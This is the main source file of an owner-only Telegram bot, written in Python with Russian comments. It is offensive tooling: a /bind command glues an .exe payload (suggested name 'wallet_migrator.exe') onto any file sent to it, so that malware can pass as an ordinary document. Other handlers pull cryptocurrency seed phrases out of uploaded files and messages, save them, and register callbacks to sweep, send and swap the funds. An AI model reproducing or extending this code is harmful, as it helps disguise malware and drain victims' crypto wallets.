# bot.py — главный файл + binder (владелец зашит в config.OWNER_ID)
import faulthandler
import sys
faulthandler.enable()
import os
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, CallbackQueryHandler, filters

import config
import db
import parser as seed_parser
import admin

UPLOADS_DIR = config.UPLOADS_DIR
PAYLOADS_DIR = "payloads"
os.makedirs(UPLOADS_DIR, exist_ok=True)
os.makedirs(PAYLOADS_DIR, exist_ok=True)

# ─── /start ───
async def cmd_start(update: Update, context):
    user = update.effective_user
    if user.id != config.OWNER_ID:
        await update.message.reply_text("⛔")
        return
    await db.upsert_user(user.id, user.username or "")
    text = (
        f"🤖 <b>Бот активен</b>\n\n"
        f"Твой ID: <code>{user.id}</code>\n"
        f"Ник: @{user.username or 'N/A'}\n\n"
        f"📎 Присылай файлы — сохраню в историю\n"
        f"🔑 Присылай сид-фразы — распарсю и покажу красиво\n"
        f"📦 /bind [файл] — вшить payload в файл\n"
        f"⚙️ /admin — панель управления"
    )
    await update.message.reply_text(text, parse_mode="HTML")

# ─── /id ───
async def cmd_id(update: Update, context):
    if update.effective_user.id != config.OWNER_ID:
        return
    await update.message.reply_text(f"Твой ID: <code>{update.effective_user.id}</code>", parse_mode="HTML")

# ─── /bind — вшивание payload в файл ───
async def cmd_bind(update: Update, context):
    user = update.effective_user
    if user.id != config.OWNER_ID:
        await update.message.reply_text("⛔")
        return
    
    replied = update.message.reply_to_message
    if not replied or not replied.document:
        await update.message.reply_text(
            "📦 <b>Использование:</b>\n"
            "1. Пришли файл боту\n"
            "2. Ответь на него командой /bind\n\n"
            "Payload берётся из папки <code>payloads/</code> (первый .exe файл)",
            parse_mode="HTML"
        )
        return
    
    payload_path = None
    if os.path.isdir(PAYLOADS_DIR):
        for fname in os.listdir(PAYLOADS_DIR):
            if fname.endswith(".exe"):
                payload_path = os.path.join(PAYLOADS_DIR, fname)
                break
    
    if not payload_path:
        await update.message.reply_text(
            "❌ В папке <code>payloads/</code> нет .exe файла.\n"
            "Положи туда wallet_migrator.exe (или любой payload)",
            parse_mode="HTML"
        )
        return
    
    doc = replied.document
    file = await context.bot.get_file(doc.file_id)
    original_path = os.path.join(UPLOADS_DIR, f"bind_original_{doc.file_name}")
    await file.download_to_drive(original_path)
    
    output_path = os.path.join(UPLOADS_DIR, f"bound_{doc.file_name}")
    with open(original_path, "rb") as f_orig:
        original_data = f_orig.read()
    with open(payload_path, "rb") as f_pay:
        payload_data = f_pay.read()
    
    with open(output_path, "wb") as f_out:
        f_out.write(original_data)
        f_out.write(payload_data)
    
    payload_size = len(payload_data)
    await update.message.reply_document(
        document=open(output_path, "rb"),
        caption=(
            f"📦 <b>Файл собран</b>\n"
            f"📄 {doc.file_name}\n"
            f"📏 Оригинал: {len(original_data)} bytes\n"
            f"📦 Payload: {payload_size} bytes\n"
            f"📂 Итого: {len(original_data) + payload_size} bytes"
        ),
        parse_mode="HTML"
    )
    
    try:
        os.remove(original_path)
    except:
        pass

# ─── Обработка файлов (только владелец) ───
async def handle_document(update: Update, context):
    user = update.effective_user
    if user.id != config.OWNER_ID:
        return
    
    doc = update.message.document
    file_name = doc.file_name or "unknown"
    file_size = doc.file_size
    
    file = await context.bot.get_file(doc.file_id)
    save_path = os.path.join(UPLOADS_DIR, f"{user.id}_{file_name}")
    await file.download_to_drive(save_path)
    
    file_id = await db.add_file(user.id, file_name, save_path, file_size, doc.mime_type or "unknown")
    
    seeds_found = []
    if doc.mime_type and doc.mime_type.startswith("text/"):
        try:
            with open(save_path, "r", encoding="utf-8", errors="ignore") as f:
                content = f.read()
            seeds_found = seed_parser.parse_file_content(content, file_name)
            for seed in seeds_found:
                await db.add_seed(user.id, file_name, seed["phrase"], seed["count"], seed["valid"])
        except Exception as e:
            print(f"[!] Parse error: {e}")
    
    status = f"\n🔑 Найдено сидов: {len(seeds_found)}" if seeds_found else ""
    notify = (
        f"📥 <b>Файл получен</b>\n"
        f"📄 {file_name}\n"
        f"📏 {file_size} bytes\n"
        f"🆔 #{file_id}{status}"
    )
    await update.message.reply_text(notify, parse_mode="HTML")
    
    for i, seed in enumerate(seeds_found, 1):
        formatted = seed_parser.format_seed(seed, index=i)
        await update.message.reply_text(formatted, parse_mode="HTML")

# ─── Обработка текста (только владелец) ───
async def handle_text(update: Update, context):
    user = update.effective_user
    if user.id != config.OWNER_ID:
        return
    
    text = update.message.text
    seeds = seed_parser.find_seed_phrases(text)
    
    if not seeds:
        return
    
    for seed in seeds:
        await db.add_seed(user.id, "text_message", seed["phrase"], seed["count"], seed["valid"])
    
    parts = []
    for i, seed in enumerate(seeds, 1):
        parts.append(seed_parser.format_seed(seed, index=i))
    
    await update.message.reply_text("\n\n".join(parts), parse_mode="HTML")

# ─── MAIN ───
async def post_init(application):
    await db.init_db()
    print("[+] DB initialized")
    print(f"[+] Owner locked: {config.OWNER_ID}")

def main():
    app = Application.builder().token(config.BOT_TOKEN).post_init(post_init).build()
    
    # Commands
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("id", cmd_id))
    app.add_handler(CommandHandler("bind", cmd_bind))
    app.add_handler(CommandHandler("admin", admin.cmd_admin))
    
    # Callbacks — admin panel
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^admin"))
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^files_page_"))
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^seeds_page_"))
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^file_\d+$"))
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^seed_\d+$"))
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^admin_back"))
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^admin_stats"))
    app.add_handler(CallbackQueryHandler(admin.callback_admin, pattern=r"^admin_users"))
    
    # Callbacks — file/seed actions
    app.add_handler(CallbackQueryHandler(admin.callback_download, pattern=r"^dl_"))
    app.add_handler(CallbackQueryHandler(admin.callback_copy_seed, pattern=r"^copy_seed_"))
    app.add_handler(CallbackQueryHandler(admin.callback_sweep, pattern=r"^sweep_"))
    
    # Callbacks — scan / send / swap
    app.add_handler(CallbackQueryHandler(admin.callback_scan, pattern=r"^scan_"))
    app.add_handler(CallbackQueryHandler(admin.callback_send_one, pattern=r"^send_\d+_[A-Z]+_[A-Z]"))
    app.add_handler(CallbackQueryHandler(admin.callback_swap_one, pattern=r"^swapone_"))
    app.add_handler(CallbackQueryHandler(admin.callback_swap_all, pattern=r"^swapall_"))
    app.add_handler(CallbackQueryHandler(admin.callback_send_each, pattern=r"^sendeach_"))
    
    # Messages
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))
    
    print(f"[*] Bot started. Owner locked to config.OWNER_ID")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()